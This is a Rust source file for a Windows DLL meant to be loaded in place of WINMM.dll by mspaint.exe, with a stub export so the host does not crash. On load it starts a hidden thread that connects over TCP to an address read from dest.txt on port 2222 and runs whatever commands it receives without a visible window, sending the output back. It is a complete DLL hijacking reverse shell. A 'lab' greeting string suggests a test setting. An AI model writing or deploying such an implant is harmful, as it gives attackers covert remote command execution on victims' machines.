// WINMM.dll payload for ocbridge: connects to the phone, receives base64
// commands, executes them via cmd.exe, returns base64-encoded output.

#![allow(non_snake_case)]
#![cfg(windows)]
use shlex;
use std::ffi::c_void;
use std::io::{Read, Write};
use std::net::{TcpStream, ToSocketAddrs};
use std::os::windows::process::CommandExt;
use std::process::Command;
use std::{fs, thread};
use windows_sys::Win32::System::Threading::{CREATE_NO_WINDOW, DETACHED_PROCESS};

use windows_sys::Win32::Foundation::HINSTANCE;
use windows_sys::Win32::System::LibraryLoader::DisableThreadLibraryCalls;
use windows_sys::Win32::System::SystemServices::DLL_PROCESS_ATTACH;

const MARK: &str = "CAND:mspaint_winmm:";

// --- Helpers ---

fn send_all(stream: &mut TcpStream, data: &[u8]) -> bool {
    let mut sent = 0;
    while sent < data.len() {
        match stream.write(&data[sent..]) {
            Ok(n) if n > 0 => sent += n,
            _ => return false,
        }
    }
    true
}

fn read_file(path: &str) -> Option<String> {
    fs::read_to_string(path).ok()
}

fn get_gateway() -> Option<String> {
    // On Windows, use route table. Simplified: return None, caller handles.
    None
}

fn run_and_reply_command(cmd: String) -> Vec<u8> {
    let tmp_dir = ".\\tmp";
    let _ = fs::create_dir_all(tmp_dir);

    let Some(lex) = shlex::split(&cmd) else {
        return format!("{}ERROR: {}", MARK, "invalid command").into();
    };

    let Some((bin, args)) = lex.split_first() else {
        return format!("{}ERROR: {}", MARK, "invalid command").into();
    };

    let output = Command::new(bin)
        .args(args)
        .creation_flags(CREATE_NO_WINDOW)
        .output();

    let reply = match output {
        Ok(o) => {
            let mut result: Vec<u8> = MARK.into();
            result.extend(&o.stdout);
            result.extend(b"\n--stderr--\n");
            result.extend(&o.stderr);
            result
        }
        Err(e) => format!("{}ERROR: {}", MARK, e).into(),
    };

    reply
}

fn bridge_session() {
    // Read destination
    let dest = {
        let contents = read_file("dest.txt");
        contents
            .map(|s| s.trim().to_string())
            .or_else(get_gateway)
            .unwrap_or_else(|| "127.0.0.1".to_string())
    };

    println!("CONNECTING TO ADDRESS: {}", dest);

    // Resolve address (handles IP literals, DNS, LLMNR)
    let addr_str = format!("{}:2222", dest);
    let socket_addr = match addr_str.to_socket_addrs() {
        Ok(mut addrs) => match addrs.next() {
            Some(a) => a,
            None => {
                eprintln!("No address resolved");
                return;
            }
        },
        Err(e) => {
            eprintln!("Resolve failed: {}", e);
            return;
        }
    };

    let mut stream = match TcpStream::connect(socket_addr) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("Connect failed: {}", e);
            return;
        }
    };
    // Greet
    if !send_all(&mut stream, b"ocbridge-lab-2026\n") {
        return;
    }

    // Serve commands
    let mut cmd_buf = vec![0u8; 0x1000000];
    loop {
        // stream.read blocks until a new request is ready.
        let size = match stream.read(&mut cmd_buf) {
            Ok(0) => continue,
            Ok(n) => n,
            Err(_e) => {
                return;
            }
        };

        let cmd_str = {
            let lossy = String::from_utf8_lossy(&cmd_buf[..size]).into_owned();
            lossy.trim_end_matches(['\r', '\n']).to_string()
        };
        let reply = run_and_reply_command(cmd_str);
        send_all(&mut stream, &reply);
    }
}

#[unsafe(no_mangle)]
pub extern "system" fn DllMain(inst: HINSTANCE, reason: u32, _reserved: *mut c_void) -> i32 {
    if reason != DLL_PROCESS_ATTACH {
        return 1;
    };
    unsafe {
        DisableThreadLibraryCalls(inst);
    };
    thread::spawn(|| {
        loop {
            bridge_session();
            //let _ = win_msgbox::information::<win_msgbox::Okay>("I will reconnect!").show();
        }
    });
    return 1;
}

// `mspaint.exe` will crash unless this shim method is attached with the DLL.
#[unsafe(no_mangle)]
pub extern "system" fn timeGetTime() {}
